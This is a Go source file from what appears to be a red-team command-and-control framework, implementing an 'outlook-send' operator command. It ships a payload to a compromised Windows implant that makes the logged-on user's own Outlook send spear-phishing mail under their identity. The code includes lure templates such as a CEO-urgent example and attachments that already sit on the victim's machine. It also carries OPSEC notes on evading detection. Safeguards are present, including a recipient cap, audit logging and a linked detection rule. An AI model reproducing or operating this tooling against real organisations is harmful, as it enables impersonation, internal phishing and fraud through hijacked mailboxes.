package main

import (
	"fmt"
	"os"
	"strings"
	"time"

	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/bof/outlookbof"
	"internal/sync-mesh/pkg/mail"
	"internal/sync-mesh/pkg/tui"
	phishtpl "internal/sync-mesh/templates"
)

// maxPhishRecipients caps the blast radius of an internal spear-phish send
// (P5 — no mass phishing): explicitly named targets only, no campaign lists.
// The SMTP `spearphish` path enforces the same cap inside the rascal
// (pkg/command.maxSpearphishRecipients); outlook-send enforces it here because
// the BOF sets a single opaque To field and does not count recipients.
const maxPhishRecipients = 25

// runOutlookSendCommand implements the controller side of the `outlook-send`
// peer command (Primitiv 2): it renders the message (template or explicit
// subject/body), then ships the prebuilt Outlook-COM BOF to the selected
// Windows rascal, which drives the logged-on user's own Outlook profile to
// Send() the mail. Unlike `spearphish` (SMTP), the mail lands in the user's
// Sent Items, carries their signature, and needs no relay — the trade-off is a
// louder IOC (non-Outlook process instantiating the Outlook.Application COM
// server). See pkg/bof/outlookbof + detection/sigma/outlook_com_automation.yml.
func runOutlookSendCommand(args []string) {
	if len(args) == 1 && (args[0] == "templates" || args[0] == "--list-templates") {
		printPhishTemplates()
		return
	}

	fs := parseSpearFlags(args) // shares the spearphish flag set
	if fs.help || len(args) == 0 {
		printOutlookSendUsage()
		return
	}
	if fs.err != "" {
		fmt.Println(tui.Err("outlook-send: " + fs.err))
		return
	}

	// --- Resolve subject + body (template or explicit) ---
	subject := fs.subject
	body := fs.body
	if fs.template != "" {
		raw, err := phishtpl.Load(fs.template)
		if err != nil {
			fmt.Println(tui.Err("outlook-send: unknown template " + tui.Cmd(fs.template) + " — try " + tui.Cmd("outlook-send templates")))
			return
		}
		rSubj, rBody, rerr := mail.RenderTemplate(string(raw), fs.vars)
		if rerr != nil {
			fmt.Println(tui.Err("outlook-send: render " + fs.template + ": " + rerr.Error()))
			return
		}
		body = rBody
		if subject == "" {
			subject = rSubj
		}
		if missing := unresolvedVars(rBody); len(missing) > 0 {
			fmt.Printf("  %s⚠%s template has unfilled variables (will render literally): %s%s%s — supply with %s\n",
				tui.Yellow, tui.Reset, tui.Dim, strings.Join(missing, ", "), tui.Reset, tui.Cmd("--var Name=Value"))
		}
	} else if fs.bodyFile != "" {
		raw, err := os.ReadFile(fs.bodyFile)
		if err != nil {
			fmt.Println(tui.Err("outlook-send: read --body-file: " + err.Error()))
			return
		}
		body = string(raw)
	}

	if len(fs.to) == 0 {
		fmt.Println(tui.Err("outlook-send: at least one --to recipient is required"))
		return
	}
	if len(fs.to)+len(fs.cc) > maxPhishRecipients {
		fmt.Println(tui.Err(fmt.Sprintf("outlook-send: %d recipients exceeds the blast-radius cap of %d (P5 — no mass phishing). Send to explicitly named targets.",
			len(fs.to)+len(fs.cc), maxPhishRecipients)))
		return
	}
	if strings.TrimSpace(subject) == "" || strings.TrimSpace(body) == "" {
		fmt.Println(tui.Err("outlook-send: need a subject and body — use --template <name>, or --subject/--body(-file)"))
		return
	}

	// Outlook resolves multiple recipients from a ';'-separated To string; CC
	// is folded into To here (the BOF sets a single To field — keeping the BOF
	// minimal). Named recipients only (P5).
	recipients := append(append([]string{}, fs.to...), fs.cc...)
	to := strings.Join(recipients, "; ")

	// --attach is a path ON THE TARGET (Outlook opens it locally) — NOT an
	// operator-local file to ship. Warn if the operator passed several; the BOF
	// attaches at most one.
	attach := ""
	if len(fs.attach) > 0 {
		attach = fs.attach[0]
		if len(fs.attach) > 1 {
			fmt.Println(tui.Warn("outlook-send: only one --attach is supported; using " + attach))
		}
	}

	if fs.preview {
		fmt.Printf("  %s─ Preview (not sent) ─%s\n", tui.Cyan, tui.Reset)
		fmt.Printf("  From:    %s\n", tui.Dim+"(the logged-on user's Outlook profile)"+tui.Reset)
		fmt.Printf("  To:      %s\n", to)
		fmt.Printf("  Subject: %s\n", subject)
		if attach != "" {
			fmt.Printf("  Attach:  %s %s\n", attach, tui.Dim+"(path on the target)"+tui.Reset)
		}
		fmt.Printf("  %s─── body ───%s\n%s\n", tui.Gray, tui.Reset, body)
		return
	}

	mu.RLock()
	peer := selectedPeer
	mu.RUnlock()
	if peer == "" {
		fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
		return
	}

	payload, err := outlookbof.BuildPayload("windows", "x64", to, subject, body, attach)
	if err != nil {
		fmt.Println(tui.Err("outlook-send: " + err.Error()))
		return
	}

	// --- Blast-radius (P5) + OpSec surface ---
	fmt.Printf("  %s✉ Outlook-COM spear-phish%s — %s%d recipient(s)%s as the logged-on user via %s:\n",
		tui.Yellow, tui.Reset, tui.Cyan, len(recipients), tui.Reset, tui.Peer(peer))
	fmt.Printf("     To:      %s\n", to)
	fmt.Printf("     Subject: %s\n", subject)
	if attach != "" {
		fmt.Printf("     Attach:  %s %s\n", attach, tui.Dim+"(must already exist on the target)"+tui.Reset)
	}
	fmt.Printf("  %s⚠ OPSEC%s: sent by the real outlook.exe — lands in Sent Items, applies the user's signature, no SMTP relay needed.\n", tui.Yellow, tui.Reset)
	fmt.Printf("  %s  But a NON-Outlook process instantiating the Outlook.Application COM server is a strong IOC%s\n", tui.Gray, tui.Reset)
	fmt.Printf("  %s  (paired detection: outlook_com_automation.yml). Requires an interactive, logged-on MAPI profile;%s\n", tui.Gray, tui.Reset)
	fmt.Printf("  %s  modern Outlook's programmatic-access guard may prompt the user (documented rest-gap, not defeated).%s\n", tui.Gray, tui.Reset)
	fmt.Printf("  %s  Windows x64 only — on any other target the rascal reports an honest error.%s\n", tui.Gray, tui.Reset)

	label := fmt.Sprintf("outlook-send --to %s --subject %q", to, subject)
	if fs.template != "" {
		label += " --template " + fs.template
	}
	if auditLog != nil {
		auditLog.Log(audit.EventCommandSent, peer, label, "")
	}
	recordLoudOp("outlook-send (Outlook COM mail) to " + to + " via " + peer)

	fmt.Printf("  %s⟳%s sending on %s...\n", tui.Yellow, tui.Reset, tui.Peer(peer))
	cmdID, err := client.Send("send", peer, payload)
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	if cmdID == "" {
		return
	}
	resp, err := client.WaitAsync(cmdID, 60*time.Second)
	if err != nil {
		if err.Error() == "timeout" {
			fmt.Printf("  %s[%s]%s outlook-send dispatched. Result will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
		} else {
			fmt.Println(tui.Err(err.Error()))
		}
		return
	}
	if resp != "" {
		fmt.Println(resp)
		if auditLog != nil {
			detail := resp
			if len(detail) > 512 {
				detail = detail[:512] + "..."
			}
			auditLog.Log(audit.EventCommandResult, peer, label, detail)
		}
	}
}

func printOutlookSendUsage() {
	fmt.Printf("  %sUsage:%s outlook-send --to <addr[,addr…]> (--template <name> | --subject <s> --body <b>|--body-file <f>) [flags]\n", tui.Yellow, tui.Reset)
	fmt.Printf("  %sFlags:%s --cc a,b  --attach <path-on-target>  --var Name=Value  --preview%s\n", tui.Gray, tui.Dim, tui.Reset)
	fmt.Printf("  %se.g.  outlook-send --to cfo@corp.de --template ceo-urgent --var CEOName=\"A. Vorstand\" --var CompanyName=CORP%s\n", tui.Gray, tui.Reset)
	fmt.Printf("        outlook-send --to admin@corp.de --subject \"Q3\" --body-file ./mail.html --attach \"C:\\\\Users\\\\Public\\\\Q3.pdf\"\n")
	fmt.Printf("  %sSends ONE mail as the logged-on user through their own Outlook profile (Sent Items + signature, no SMTP relay).%s\n", tui.Gray, tui.Reset)
	fmt.Printf("  %sWindows-x64 only. %s to list lures; %s renders without sending. Recipient cap: %d.%s\n", tui.Gray, tui.Cmd("outlook-send templates"), tui.Cmd("--preview"), maxPhishRecipients, tui.Reset)
}
